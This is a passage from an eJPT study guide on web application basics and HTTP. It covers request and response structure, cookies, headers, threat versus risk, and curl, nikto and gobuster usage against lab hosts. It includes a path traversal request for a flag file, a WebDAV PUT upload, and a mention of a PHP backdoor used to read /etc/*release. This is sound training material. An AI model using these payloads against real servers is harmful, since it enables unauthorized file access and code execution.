# eJPT Study Guide: Module 5 Introduction to the Web and HTTP Protocol

Source: INE eJPT course, module "5 Web Application Penetration Testing:
Introduction to the Web & HTTP Protocol".

Order of blocks follows the order of the course screenshots, pages 1 to 44.
This module is the ground floor of web testing. It does not teach you to
exploit a web application yet. It teaches you what a web application is made
of, how a browser and a server talk, what every line of an HTTP message
means, and how to read that conversation with your own tools. Everything in
the web half of the exam stands on this page.

## 1. Module at a Glance

**Module name:** 5 Web Application Penetration Testing: Introduction to the
Web and HTTP Protocol.

The course lists seven topics for this module:

1. Introduction To Web Application Security Testing
2. Common Web Application Threats
3. Web Application Architecture
4. Web Application Technologies
5. HTTP Protocol Fundamentals
6. HTTP Requests & Responses
7. HTTPS

**Exam domains fed:**

- Web Application Penetration Testing (15 percent): the home domain. This
  module is the vocabulary the rest of the web material assumes.
- Assessment Methodologies (25 percent): spidering, crawling, directory
  bruteforcing and CMS fingerprinting are information gathering with a URL
  instead of an IP address.
- Host and Network Penetration Testing (35 percent): a web shell is a host
  foothold. The upload and command execution on pages 29 to 31 is the same
  skill as module 4.4, reached through port 80.
- Host and Networking Auditing (25 percent): reading a server banner, a
  cookie, a header and a directory listing is auditing a system from the
  outside.

**What the exam expects from this module:** you see a URL and you can name
the parts. You capture a request and you can read every line. You know which
method changes state and which does not. You can tell a 200 from a 302 from a
308. You can point a tool at a login form and explain what it sent. The exam
does not ask you to recite the OSI model. It asks what this header does and
what that status code means.

**The 10 things to remember most:**

1. A web application is a client-server program. The browser asks, the server
   answers, and the database is behind the server.
2. Security testing finds weaknesses. Penetration testing exploits them.
   That single difference is the most examined idea in the module.
3. A threat is a possible danger. A risk is that danger multiplied by
   likelihood and impact. Threats exist whether or not you are exposed.
4. The client side is HTML, CSS and JavaScript. It runs on the user's machine
   and the user can change it. Never trust it.
5. The server side is the web server, the application server, the database
   server and the language that glues them.
6. HTTP is a stateless, text-based, application layer protocol over TCP.
   Stateless means every request stands alone, which is why cookies exist.
7. A request is a request line, headers, a blank line, and an optional body.
   A response is a status line, headers, a blank line, and an optional body.
8. `GET` reads, `POST` submits, `PUT` replaces, `PATCH` modifies, `DELETE`
   removes, `HEAD` reads headers only, `OPTIONS` lists what is allowed.
9. `curl -v` shows the whole conversation. `curl -I` sends `HEAD`.
   `curl -X` changes the method. `--upload-file` sends a `PUT`.
10. HTTPS is HTTP carried inside TLS. It protects the wire, not the
    application. A vulnerable app is still vulnerable over HTTPS.

**Skill checklist (I can ...):**

- I can define a web application and give four examples.
- I can explain the client-server model and what stateless means.
- I can tell security testing apart from penetration testing.
- I can define threat and risk and give an example of each.
- I can name the seven components of a web application.
- I can name the client-side and server-side technologies.
- I can explain what JSON, XML, REST and SOAP are for.
- I can read the architecture diagram and say where a bug would sit.
- I can describe how a browser turns HTML into a page.
- I can write out a raw HTTP request from memory.
- I can explain the Host header and why one IP serves many sites.
- I can explain `Accept-Encoding` and `Connection: keep-alive`.
- I can read a status line and a header block.
- I can explain what `Cache-Control: no-store` prevents.
- I can capture a request with `curl -v` and read it.
- I can send `OPTIONS`, `POST`, `PUT` and `DELETE` with `curl`.
- I can spot WebDAV from an `Allow` header and use it to upload a file.
- I can explain what HTTPS adds and what it does not add.
- I can tell spidering from crawling.
- I can run `gobuster dir` and filter status codes.
- I can explain why CMS and WordPress are tested differently.

> **REMEMBER:** Every technique in this guide is for authorized labs and
> legal practice only. Use it on systems you own or have written
> permission to test.

## 2. Big Picture Map

One request, end to end. Every block in this module is a label on this
picture:

```text
+-------------+        +----------------+        +------------+
|   BROWSER   |        |   WEB SERVER   |        |  DATABASE  |
| HTML CSS JS |        | PHP Python JS  |        |  MySQL     |
+-------------+        +----------------+        +------------+
       |                       |                       |
       | 1 HTTP request        |                       |
       |---------------------->|                       |
       |                       | 2 query               |
       |                       |---------------------->|
       |                       | 3 rows                |
       |                       |<----------------------|
       | 4 HTTP response       |                       |
       |<----------------------|                       |
       |                       |                       |
       v                       v                       v
   renders                 logs, WAF              stores data
```

The left box is the client side. The middle box is the server side. The right
box is storage. Step 1 and step 4 are the only two steps you can see from
outside, and they are the two steps this module teaches you to read.

The seven topics and the question each one answers:

| Topic | Question it answers |
|---|---|
| Introduction to security testing | What is the job, how is it not pentest? |
| Common threats | What goes wrong in web applications? |
| Architecture | What are the parts, and where do they sit? |
| Technologies | What is each part built from? |
| HTTP fundamentals | How do the two ends talk? |
| Requests and responses | What does each line of the conversation mean? |
| HTTPS | What changes when the conversation is encrypted? |

**Where this module sits in the course.** Modules 1 and 4 are about networks
and hosts. Module 5 opens a second front. The target is no longer a machine
you scan. It is an application you talk to, and the attack surface is every
parameter, header, cookie and path it accepts. Module 5 is the map of that
surface. Later web modules fill in the attacks.

The module has three parts. Pages 1 to 17 are concepts: what a web app is,
why it is attacked, how it is built, and how a browser renders it. Pages 18
to 32 are HTTP: the protocol, every header the course covers, real `curl`
captures, and HTTPS. Pages 33 to 44 are practice: spidering and crawling, a
four-flag CTF against a small web app, directory bruteforcing with Gobuster,
and CMS and WordPress testing.

**The one idea that ties it together.** A web application is a conversation
you are allowed to read. Every tool in this module does the same thing: it
shows you the conversation, or it sends a line the developer did not expect.
Once you can read a request and a response without guessing, the attacks
become obvious, because each one is a normal line with one field changed.

## 3. Concept-by-Concept Guide

Thirty-four blocks follow the pages in order. Each block keeps its theory, its
commands, and its example together, so you never have to jump to a separate
command list.

### 3.1 What a Web Application Is

**In one line.** A web application is a program that runs on a server and is
used through a browser, so the user installs nothing and the developer
controls everything.

**Theory plus analogy.** The course defines web applications as software
programs that run on web servers and are accessible over the internet through
web browsers. They are built to provide interactive and dynamic
functionality: the user performs tasks, reads information, and changes data
online.

Think of a restaurant. A static website is a menu pinned to the wall. A web
application is the whole restaurant: you order, the kitchen cooks, the till
records, and the stock list changes. The browser is the dining room. The
server is the kitchen. You never see the kitchen, but everything you eat
comes from it.

The technical detail is that the word "application" means state. A static
page returns the same bytes to everyone. An application returns different
bytes depending on who you are, what you asked for, and what is in the
database. That difference is the whole reason web security exists: where
there is state, there is something worth stealing, and where there is input,
there is a way in.

The course gives four examples: social media platforms such as Facebook and
Twitter, online email such as Gmail and Outlook, e-commerce such as Amazon
and eBay, and cloud productivity tools such as Google Workspace and Microsoft
Office 365. All four take input, keep state, and hold data that somebody
wants.

**How it works.**

1. The user opens a browser and types a URL.
2. The browser resolves the name, connects to the server, and sends a request.
3. The server runs code, which may read or write a database.
4. The server builds a response and sends it back.
5. The browser renders the response and runs any JavaScript in it.
6. The cycle repeats for every click, every form, and every background call.

**Hands-on.** The fastest way to see that a page is generated rather than
stored is to ask for it twice and compare. The `curl` tool prints the raw
response body, with no browser rendering in the way.

```bash
curl -s http://demo.ine.local/ | head -20
```

Part by part:

- `curl` is a command-line HTTP client. It sends exactly the request you
  describe and prints exactly what comes back.
- `-s` means silent. It hides the progress meter so the output is only the
  response.
- `http://demo.ine.local/` is the URL. The scheme is `http`, the host is
  `demo.ine.local`, and the path is `/`.
- `| head -20` keeps the first 20 lines so a long page does not flood the
  terminal.

Sample output shape:

```text
<!DOCTYPE html>
<html>
<head>
<title>CTF Challenge</title>
</head>
<body>
```

How to read it: the body is HTML, which means the browser will parse it into
a page. If the same URL returned different HTML on a second request, or
returned a name you typed, the page is generated by code and the code is
reading your input.

Variations:

- `curl -s -o page.html http://demo.ine.local/` saves the body to a file
  instead of printing it.
- `curl -s -i http://demo.ine.local/` includes the response headers, which
  is where the server tells you what it is.
- `curl -s -L http://demo.ine.local/` follows redirects, which matters when
  the first answer is a 302.

Mistakes:

- Assuming a page is static because it looks static. A login form that
  returns the same HTML to everyone is still an application.
- Forgetting that `curl` does not run JavaScript. A page that builds itself
  in the browser will look empty in `curl`, and that is not a bug in `curl`.

**Worked example.** In CTF 1 the target is `http://target.ine.local`. A
request for `/` returns a page titled "CTF Challenge" with a navigation bar
reading Home, Login, About. Nothing in that page is secret. The value is in
the links: `/login` and `/about` are named, and `/secured` is not. The
application tells you two of its three doors and hides the third, which is
exactly the situation directory bruteforcing exists to fix.

**Lab question angle.** Expect a question that shows a URL and asks which
part is the host, which is the path, and which is the query string. Expect a
second that asks why a web application is a bigger target than a static site.
The answer is state and input: it holds data and it accepts instructions.

**Why it works and how defenders stop it.** Web applications are reachable
by anyone on the internet, which is the point and the problem. A defender
cannot rely on network position, so the controls move into the application:
authentication, authorization, input validation, output encoding, and a WAF
in front. None of those controls is visible from the outside until you test
for it, which is why the rest of this module is about reading what the
application tells you.

**Memory aid.** Static page, same bytes for everyone. Web app, different
bytes for you. Different bytes means state, and state means something to
steal.

### 3.2 How Web Applications Work

**In one line.** A web application works because a browser asks a question
over the internet and a server answers it, and because the application
remembers you even though the protocol does not.

**Theory plus analogy.** The course gives five properties. Client-server
architecture: the logic and the data live on a web server and users reach it
with a browser. User interface: the interface is built from HTML, CSS and
JavaScript. Internet connectivity: the application needs a network, and the
user acts by sending requests. Cross-platform compatibility: any device with
a browser can use it, with no installation. Statelessness: HTTP does not
remember, so the application must manage sessions itself.

Think of a bank teller who has no memory. Every time you walk up you must
show your ID and say what you want. That is HTTP. The bank works because you
carry a passbook, and the teller checks the passbook against a ledger. The
passbook is a cookie. The ledger is the session store. The teller never
remembers you; the system does.

The technical detail is that statelessness is a design choice, not a flaw.
Because each request stands alone, any server in a pool can answer any
request, which is what makes scaling possible. The cost is that identity has
to travel with every request, in a cookie, a token, or a header. That travel
is the attack surface: if an attacker can read or forge the thing that
travels, the application believes them.

**How it works.**

1. The browser sends a request to the server. The request carries the method,
   the path, the headers, and sometimes a body.
2. The server identifies the user from a cookie or a token in the headers.
3. The server runs application code, which reads or writes the database.
4. The server builds a response with a status code, headers and a body.
5. The browser renders the body and stores any cookie the response set.
6. The next request carries that cookie, and the cycle continues.

**Hands-on.** The property you can prove in one command is statelessness.
Ask for the same page twice with no cookie and compare.

```bash
curl -s -D - -o /dev/null http://demo.ine.local/login.php
```

Part by part:

- `-D -` dumps the response headers to standard output. The dash means
  "write them here, not to a file".
- `-o /dev/null` throws the body away, so only the headers remain.
- The URL is the login page, which is the page most likely to set a cookie.

Sample output from the module's own capture, trimmed to the useful lines:

```text
HTTP/1.1 200 OK
Date: Tue, 25 Jul 2023 22:51:47 GMT
Server: Apache
X-Powered-By: PHP/5.5.9-1ubuntu4.25
Set-Cookie: PHPSESSID=4kdjee8snv5s820pemr41p6973; path=/
Cache-Control: no-store, no-cache, must-revalidate
Content-Type: text/html
```

How to read it: `Set-Cookie` is the server handing you the passbook. The
value `PHPSESSID=4kdjee8snv5s820pemr41p6973` is a session identifier. On the
next request the browser sends it back in a `Cookie` header, and the server
uses it to look up who you are. Nothing in the request itself says "I am
logged in". The cookie says it, and the server believes the cookie.

Variations:

- `curl -s -D - -o /dev/null -b "PHPSESSID=..."` sends a cookie you already
  have, which is how you test a session without a browser.
- `curl -s -D - -o /dev/null -c jar.txt` writes the cookies to a file you
  can read and reuse.
- `curl -s -D - -o /dev/null -H "Cookie: Name=John"` sets a header by hand
  when you want to test one value at a time.

Mistakes:

- Thinking the cookie is encrypted because it looks random. A session ID is
  usually a random lookup key, not a secret. Its security comes from being
  unguessable and from being tied to a server-side record.
- Assuming a new cookie means a new user. The same user gets a new session
  ID after every login, and sometimes after every request.

**Worked example.** On page 28 the course sends a login with `curl` and gets
back two `Set-Cookie` headers: a `PHPSESSID` and a `Name=John` cookie with an
expiry of `Thu, 22-Aug-2024 10:37:31 GMT` and `Max-Age=2592000`, which is 30
days. The response is a `302 Found` with `Location: /index.php`. Read
together: the credentials were accepted, the server started a session, it
also stored the display name on the client for 30 days, and it told the
browser to go to the index. A single response answered "did that login
work?" without a browser and without guessing.

**Lab question angle.** Expect a question that gives you a response with a
`Set-Cookie` header and asks what the client does next. The answer is: it
stores the cookie and sends it in a `Cookie` header on every later request to
that host. Expect a second question on why HTTP being stateless matters for
security. The answer is that identity travels in something the client holds,
so that something becomes a target.

**Why it works and how defenders stop it.** Statelessness works because the
server keeps the truth and the client keeps only a key. Defenders protect it
with three controls: a session ID long enough to be unguessable, a
`Secure` and `HttpOnly` cookie so scripts cannot read it and it never travels
in clear text, and a fresh session ID at login so a pre-login ID cannot be
reused. When any of those is missing, the cookie becomes the attack.

**Memory aid.** HTTP forgets. The cookie remembers. The server decides
whether to believe the cookie.

### 3.3 Web Application Security and Why It Matters

**In one line.** Web application security is the work of keeping the
confidentiality, integrity and availability of the data an application
processes, and web applications are attacked because they are public and
they hold things worth taking.

**Theory plus analogy.** The course defines web application security as the
part of cybersecurity that protects web applications from threats,
vulnerabilities and attacks. Its primary objective is to ensure the
confidentiality, integrity and availability of the data the application
processes, while reducing the risk of unauthorized access, data breaches and
service disruption. Web applications are attractive targets because they are
publicly accessible and because they hold personal information, financial
data and intellectual property.

Think of a shop on a high street. It has to be open to the public, it has to
keep money in the till, and it has to keep the stockroom locked. Those three
needs pull against each other, and every control is a compromise between
them. A web application has the same three needs and the same tension.

The technical detail is the CIA triad, and the course names it directly.
Confidentiality means only the right people read the data. Integrity means
only the right people change it. Availability means the right people can
reach it when they need it. Every web vulnerability you will meet damages at
least one of the three. SQL injection damages confidentiality and integrity.
A denial of service damages availability. A defacement damages integrity and
reputation.

The course gives six reasons the topic matters. Protection of sensitive data:
applications handle personal information, financial details and login
credentials, and a breach exposes them and creates privacy and compliance
problems. Safeguarding user trust: users expect security, and an incident
costs customers, reputation and publicity. Protection against DDoS: web
applications are frequent targets of attacks that overwhelm infrastructure.
Maintaining business continuity: downtime costs productivity, so robust
security protects revenue. Preventing defacement and data manipulation:
vulnerabilities let attackers alter content or inject code, which damages
brand and credibility. And the general point that impact and severity vary by
application, so security has to be proactive rather than reactive.

**How it works.**

1. The organization decides what data the application holds and how bad it
   would be to lose it.
2. It applies controls: authentication, authorization, validation, encoding,
   encryption, logging.
3. It tests the controls, by review, by scanning, and by attack.
4. It fixes what the tests find and repeats.
5. It monitors, because a control that worked last month can break with a
   new plugin or a new feature.

**Hands-on.** The cheapest security check you can run against any web
application is to ask it what it is. The response headers answer.

```bash
curl -s -I http://192.191.151.3/
```

Part by part:

- `-I` sends a `HEAD` request. The server returns the headers and no body.
- The URL is the lab host used throughout pages 25 to 31.

Sample output, from the module's own capture:

```text
HTTP/1.1 200 OK
Date: Tue, 25 Jul 2023 22:56:22 GMT
Server: Apache
X-Powered-By: PHP/5.5.9-1ubuntu4.25
Set-Cookie: PHPSESSID=v0ml1759oui3n8aagn63ladba4; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Type: text/html
```

How to read it: `Server: Apache` names the web server. `X-Powered-By:
PHP/5.5.9-1ubuntu4.25` names the language and the exact build. That single
line is a gift to an attacker: PHP 5.5 is end of life, and the `-1ubuntu4.25`
suffix says which Ubuntu package revision is installed, which narrows the
known vulnerabilities to a short list. `Cache-Control: no-store` is a good
sign, because it stops a shared cache from holding a page that belongs to one
user.

Variations:

- `curl -s -I https://host/` does the same over TLS, which also shows you the
  certificate chain if you add `-v`.
- `curl -s -I http://host/nonexistent` shows how the server answers a miss,
  which tells you whether it leaks a version in its error page.
- `nmap -sV -p 80,443 host` confirms the banner from the network side, which
  is the same evidence from a different angle.

Mistakes:

- Treating a banner as a vulnerability. A banner is a fact. It becomes a
  finding when the version has a known issue and the client cares.
- Forgetting that `X-Powered-By` can be turned off. Its absence proves
  nothing about the version.

**Worked example.** The lab host on page 25 returns `Server: Apache` and
`X-Powered-By: PHP/5.5.9-1ubuntu4.25`. Later, on page 31, the same host runs
a PHP web shell and the response body shows `DISTRIB_RELEASE=14.04` and
`DISTRIB_DESCRIPTION="Ubuntu 14.04.5 LTS"`. Two independent channels, the
header and the shell output, agree on the platform. That agreement is what
makes a finding defensible in a report.

**Lab question angle.** Expect a question that gives you a header block and
asks which line is the most useful to an attacker. The answer is the one
that names a product and a version, usually `Server` or `X-Powered-By`.
Expect a second question that asks which part of the CIA triad a defacement
damages. The answer is integrity, with reputation as the business impact.

**Why it works and how defenders stop it.** Web application security works
when controls sit at every layer: the network, the server, the framework, the
code, and the data. Defenders remove version banners, keep the platform
patched, set `no-store` on authenticated pages, and log what leaves the
server. None of that makes an application unhackable. It raises the cost of
each step and leaves a trail, which is what a defender can actually control.

**Memory aid.** Public, so it is reachable. Valuable, so it is worth
attacking. Confidentiality, integrity, availability, so you know what a bug
costs.

### 3.4 Security Practices

**In one line.** The practices are the short list of controls that stop most
web attacks, and every one of them is a control you will later test for.

**Theory plus analogy.** The course lists eight practices. Authentication and
authorization: verify who a user is and grant access by role. Input
validation: check every input so SQL injection and cross-site scripting fail.
Secure communication: use HTTPS so data in transit is protected. Secure
coding practices: follow standards so vulnerabilities are not written in the
first place. Regular security updates: patch the application and its
libraries. Least privilege: give users, processes and systems the minimum
rights they need. Web application firewalls: filter and monitor HTTP requests
and block known attack patterns. Session management: handle sessions securely
so they cannot be hijacked.

Think of a house. Locks on the doors are authentication. Who gets which key
is authorization. Checking ID at the gate is input validation. A fence is the
WAF. Locking the safe is least privilege. Changing the locks when a key goes
missing is patching. None of these alone is enough, and each one is useless
if the others are missing.

The technical detail worth holding on to is that these eight map one to one
onto the tests you will run. Authentication and authorization testing,
input validation and output encoding testing, session management testing and
API security testing are the four test types the course names on page 6. The
practices are the defence; the test types are the same list read from the
attacker's side. That symmetry is why the module teaches them together.

**How it works.**

1. Authentication proves identity. It fails when credentials are weak,
   guessable, or checked in a way that can be bypassed.
2. Authorization decides what an identity may do. It fails when the check is
   missing on the server and only present in the interface.
3. Input validation rejects or neutralizes hostile input. It fails when the
   application trusts the client.
4. Secure communication protects the wire. It fails when TLS is missing,
   weak, or stripped.
5. Least privilege limits blast radius. It fails when the application runs as
   root or as a domain administrator.
6. Patching removes known bugs. It fails when a component is end of life.
7. A WAF blocks patterns. It fails against anything that does not look like
   the pattern.
8. Session management ties the identity to the request. It fails when the
   identifier is predictable or never rotated.

**Hands-on.** The practice you can test with one request is authorization,
because a missing server-side check shows up as a page that should not load.
The CTF target on page 34 has a `/secured` directory that is not linked from
the menu.

```bash
curl -s -o /dev/null -w "%{http_code}\n" http://target.ine.local/secured/
```

Part by part:

- `-o /dev/null` discards the body.
- `-w "%{http_code}\n"` prints only the status code, then a newline.
- The URL is the unlinked directory found by Gobuster.

Sample output:

```text
308
```

How to read it: `308` is a permanent redirect, and Gobuster showed the target
as `http://target.ine.local/secured/` with a trailing slash. The server is
telling you the directory exists and wants the slash. A `404` would have meant
the path is not there. A `403` would have meant it is there and forbidden,
which is still a finding because it confirms the path. The status code alone
tells you which of those three worlds you are in.

Variations:

- `-w "%{http_code} %{size_download}\n"` adds the body size, which separates
  a real page from a custom error page that returns 200.
- `-w "%{redirect_url}\n"` prints where a redirect points.
- `-L` follows the redirect and shows the final code, which is how you prove
  the page is reachable and not just present.

Mistakes:

- Reading a 200 as proof of access. Many applications return 200 with a
  "not authorized" page inside the body. Always read the body at least once.
- Testing authorization only in the browser. The browser hides links; the
  server decides access. The two are different checks.

**Worked example.** On page 34 Gobuster finds `/about` with status 200 and
size 2858, `/login` with 200 and 3377, `/logout` with 302 and a redirect to
`/`, and `/secured` with 308 and a redirect to `/secured/`. Four paths, four
different answers, and each answer describes a different control. `/about` is
public. `/login` is public. `/logout` exists and expects a session. `/secured`
exists and is not advertised. The last one is the finding, and it came from a
status code, not from a browser.

**Lab question angle.** Expect a question that names a practice and asks
which attack it stops. Input validation stops injection. Least privilege
limits what a web shell can do. Session management stops hijacking. Expect a
second question that asks which practice is missing when an unlinked admin
page loads without a login. The answer is authorization, and specifically a
server-side check.

**Why it works and how defenders stop it.** These practices work because they
are independent. An attacker who defeats one still faces the others, and each
one costs time and noise. Defenders implement them in depth, then test them
the way this module does: from the outside, with the same requests an
attacker would send, and with the evidence written down.

**Memory aid.** Eight practices, four test types, one idea: check on the
server, never in the browser.

### 3.5 Security Testing vs Penetration Testing

**In one line.** Security testing finds weaknesses and reports them.
Penetration testing exploits them to prove they are real.

**Theory plus analogy.** The course defines web application security testing
as the process of evaluating and assessing the security aspects of web
applications to identify vulnerabilities, weaknesses and potential risks. It
involves running tests to confirm that an application resists threats and
protects data from unauthorized access. The primary goal is to uncover flaws
before an attacker does.

Web application pentesting is a subset of that work which specifically
involves attempting to exploit the vulnerabilities found. It is a simulated
attack, run by pentesters, bug bounty hunters or ethical hackers, using a
systematic and controlled approach.

Think of a building inspection. A surveyor walks the building, reads the
plans, tests the wiring and writes a report saying the fire door does not
close. That is security testing. A second team then actually props the fire
door open, walks through, and photographs what they reached. That is
penetration testing. Both are useful. Only the second one proves the door was
the problem.

The technical detail is the word "controlled". Exploitation in a pentest is
authorized, scoped and reversible. The course is careful about this: the
exploitation happens "in a controlled and authorized manner". That phrase is
the line between a pentest and an incident.

The course compares the two on four points. Scope: security testing is
broader and includes static and dynamic analysis, while pentesting focuses on
active exploitation. Objective: security testing identifies weaknesses, while
pentesting validates them and assesses the organization's ability to detect
and respond. Methodology: security testing uses manual and automated
techniques, while pentesting is predominantly manual. Exploitation: security
testing does not exploit, pentesting does.

**How it works.**

1. Security testing starts with the whole surface: code review, configuration
   review, dependency scanning, and automated scanning.
2. It records each weakness with a location and a severity.
3. Penetration testing takes the credible weaknesses and tries to exploit
   them, in the order that gives the most access for the least noise.
4. Each successful exploit is documented with the request, the response and
   the impact.
5. The report separates what was found from what was proven, because the two
   carry different weight.

**Hands-on.** The difference is visible in one command. A scanner reports a
path. An exploit proves what the path does. Here is the scanner half, using
the module's own target.

```bash
nikto -h http://demo.ine.local/index.php?page=arbitrary-file-inclusion.php \
 -Tuning 5 -o nikto.html -Format htm
```

Part by part:

- `nikto` is a web server scanner. It checks for known files, known
  misconfigurations and known vulnerable components.
- `-h` takes the host or the full URL. Here the URL includes a query string,
  so Nikto tests that parameter rather than the site root.
- `-Tuning 5` limits the scan to one tuning category. Nikto's tuning numbers
  select which families of tests run, and `5` is the file inclusion family.
- `-o nikto.html` writes the report to a file.
- `-Format htm` sets the report format to HTML.

Sample output shape:

```text
- Nikto v2.5.0
+ Target IP:    192.191.151.3
+ Target Host:  demo.ine.local
+ Target Port:  80
+ GET /index.php?page=arbitrary-file-inclusion.php
+ OSVDB-12184: /index.php?=PHPB8B5F2A0
+ 1 host(s) tested
```

How to read it: Nikto names the parameter it tested and reports what it
found. That is the security testing half: a finding with a location. It does
not prove the inclusion works. To prove it you send the request yourself with
a file you chose, and you show the file contents in the response. That second
step is the pentest.

Variations:

- `-Tuning 1` runs interesting files, `2` misconfiguration, `3` information
  disclosure, `4` injection, `9` SQL injection. Combining them, as in
  `-Tuning 123b`, widens the scan.
- `-Display V` shows verbose output, which is useful when a finding needs the
  exact request.
- `-maxtime 60s` bounds the run so a scan cannot hang an engagement.

Mistakes:

- Sending a scanner report as a pentest report. A scanner finding without a
  proof of impact is a hypothesis, and clients know the difference.
- Running Nikto without `-Tuning` on a production host. The default set is
  loud and can trip a WAF or fill a log.

**Worked example.** On page 37 the course points Nikto at
`index.php?page=arbitrary-file-inclusion.php` with `-Tuning 5`. The page name
already tells you the developer knows about the flaw, which is a strong hint
that the parameter is live. The scanner confirms the parameter exists and is
worth testing. The proof comes later, when a request with a path you control
returns a file you should not see. The module does exactly that in CTF 1 with
`view_file?file=../../../../flag.txt`, and the response contains
`FLAG1_556aa9542f7d436498429d6e1fa6a230`. Scanner, then proof.

**Lab question angle.** Expect a question that gives you two activities and
asks which is testing and which is pentesting. The tell is exploitation: if
the activity sends a payload and reads the result, it is pentesting. Expect a
second question on why a pentest is mostly manual. The answer is that
automated tools cannot judge business logic, chained access, or whether an
action is safe to take.

**Why it works and how defenders stop it.** The pair works because each one
covers the other's blind spot. Testing is broad and cheap and finds the
obvious. Pentesting is narrow and expensive and proves the dangerous. A
defender uses the first continuously and the second occasionally, and treats
the second as a test of detection as much as a test of the application.

**Memory aid.** Testing points at the door. Pentesting opens it.

### 3.6 Threat vs Risk

**In one line.** A threat is something that could hurt you. A risk is how
likely it is and how much it would cost.

**Theory plus analogy.** The course defines a threat as any potential source
of harm or adverse event that may exploit a vulnerability in a system or in an
organization's security measures. Threats can be human, such as
cybercriminals, hackers or malicious insiders, or natural, such as floods,
earthquakes or power outages. In cybersecurity the word covers malware,
phishing, denial of service and data breaches.

Risk is the potential for loss or harm resulting from a threat exploiting a
vulnerability. It combines the likelihood of the threat occurring with the
impact or severity of the result. Risk is measured as likelihood times
impact.

Think of a house on a river. The river flooding is a threat. It exists
whether or not you live there. Your risk depends on how close the house is,
how high the floor is, and what you keep downstairs. The threat is fixed. The
risk is yours, and you can change it.

The technical detail is the third element the course implies but does not
name: vulnerability. Threat times vulnerability times impact is the standard
risk equation. A threat with no vulnerability is not a risk. A vulnerability
with no threat is not a risk either. That is why the course says threats can
exist but may not pose a significant risk, depending on the vulnerabilities
and the controls in place.

**How it works.**

1. Name the threat: who or what could cause harm.
2. Name the vulnerability: what weakness would let it succeed.
3. Estimate likelihood: how often would that combination occur.
4. Estimate impact: what would it cost in money, data, downtime or trust.
5. Multiply, rank, and treat the top of the list first.

**Hands-on.** There is no command for this block, but there is a way to make
the distinction concrete with evidence. The `X-Powered-By` header is a threat
input, not a risk by itself.

```bash
curl -s -I http://192.191.151.3/ | grep -i "x-powered-by\|server"
```

Part by part:

- `-I` sends `HEAD`, so only headers come back.
- `grep -i` filters case-insensitively for the two banner headers.
- The pattern uses `\|` because basic `grep` treats the pipe as a literal
  unless escaped.

Sample output:

```text
Server: Apache
X-Powered-By: PHP/5.5.9-1ubuntu4.25
```

How to read it: the threat is "someone knows PHP 5.5 exploits". The
vulnerability is "this host runs PHP 5.5". The risk depends on whether the
host is internet-facing, whether the application uses a vulnerable function,
and what the host can reach. The banner alone does not tell you the risk. It
tells you where to look.

Variations:

- `curl -s -I http://host/ | grep -ci "php"` counts matches, which is a quick
  way to check a list of hosts.
- `nmap -sV -p 80,443 --script http-headers host` collects the same headers
  from the network side and adds the certificate.
- `whatweb http://host/` fingerprints the stack from many signals at once.

Mistakes:

- Reporting a banner as a high-risk finding. It is an information disclosure
  of low severity until you connect it to an exploitable version.
- Treating risk as a property of the threat. Two identical hosts can carry
  different risk because of what they hold and who can reach them.

**Worked example.** The module's lab host runs PHP 5.5.9 on Ubuntu 14.04,
both end of life. The threat is public exploit code for that generation of
PHP. The vulnerability is the unpatched runtime. The impact is remote code
execution as the web user. The likelihood is high, because the host is
reachable and the version is visible. That combination is a high risk, and
the module proves it on page 31 by uploading a PHP backdoor and running
`cat /etc/*release` through it. The banner was the first clue, not the
finding.

**Lab question angle.** Expect a question that gives you a threat and a
vulnerability and asks for the risk. The answer combines likelihood and
impact, and it is never just the threat name. Expect a second question that
asks whether a threat with no matching vulnerability is a risk. The answer is
no, and the reason is that risk needs all three elements.

**Why it works and how defenders stop it.** The distinction works because it
directs money. A defender cannot remove threats, so the only levers are
vulnerability and impact: patch the weakness, reduce what the host can reach,
and lower the cost of failure. That is why least privilege and segmentation
appear in every control list, and why a banner is worth removing even though
it is not a vulnerability.

**Memory aid.** Threat is the river. Vulnerability is the low floor. Risk is
the flood damage.

### 3.7 The Common Threat Table

**In one line.** Twelve named threats cover almost everything that goes wrong
in a web application, and each one is a normal feature used the wrong way.

**Theory plus analogy.** The course lists twelve threats and risks. Cross-site
scripting injects scripts into pages other users view. SQL injection
manipulates input to reach the database. Cross-site request forgery makes a
logged-in user perform an action. Security misconfiguration exposes data
through bad settings. Sensitive data exposure is weak protection of passwords
and personal information. Brute force and credential stuffing guess
credentials with automation. File upload lets an attacker place a malicious
file. DoS and DDoS overwhelm the server. SSRF makes the server send requests
on the attacker's behalf. Inadequate access controls and broken access control
both describe missing checks. Known vulnerable components bring third-party
flaws inside the application.

Think of a hotel. Every threat is a normal hotel service used by someone who
should not have it. The key card is copied. The lift goes to a floor it
should not. The luggage room accepts a bag that is not luggage. Nothing was
broken to make the attack work. The service did what it was built to do.

The technical detail is that the list is organized by where the flaw lives.
XSS, CSRF and clickjacking live in the browser. SQL injection, command
injection and file inclusion live in the server's handling of input. Access
control flaws live in the authorization layer. Misconfiguration and
vulnerable components live in the platform. That grouping is more useful than
the names, because it tells you which tool to reach for.

**How it works.**

| Threat | What it does |
|---|---|
| XSS | Injects script into pages other users view |
| SQL injection | Injects SQL through input to reach the database |
| CSRF | Makes a logged-in user act without knowing |
| Security misconfiguration | Bad server, database or framework settings |
| Sensitive data exposure | Weak protection of passwords and personal data |
| Brute force and stuffing | Automated guessing of usernames and passwords |
| File upload | Malicious upload leading to code execution |
| DoS and DDoS | Overwhelms the server so real users cannot connect |
| SSRF | Server is made to request internal or external resources |
| Inadequate access controls | Weak checks let users reach restricted areas |
| Known vulnerable components | Third-party code with known flaws inside |
| Broken access control | Missing checks expose restricted data or functions |

Note: the slide gives the same description for "Inadequate Access Controls"
and "Broken Access Control". They are treated as one idea here, and the
distinction in modern terminology is that broken access control is the
category and inadequate access control is one way to break it.

**Hands-on.** Two of the twelve can be tested with a single request each, and
both tests are safe. The first is a file upload endpoint that accepts a type
it should not.

```bash
curl -s -o /dev/null -w "%{http_code}\n" \
 http://192.191.151.3/uploads/ --upload-file hello.txt
```

Part by part:

- `--upload-file hello.txt` sends a `PUT` request with the file as the body.
- The URL ends in a slash, which tells the server the target is a directory
  and the filename comes from the local file.
- `-w "%{http_code}\n"` prints the status so you can see whether the write
  was accepted.

Sample output from the module's capture:

```text
201
```

How to read it: `201 Created` means the server stored the file. On the same
host, `OPTIONS /uploads/` returned `Allow: OPTIONS, GET, HEAD, POST, DELETE,
TRACE, PROPFIND, PROPPATCH, COPY, MOVE, LOCK, UNLOCK` and `DAV: 1,2`. That
combination is WebDAV with write access enabled. The upload threat is not a
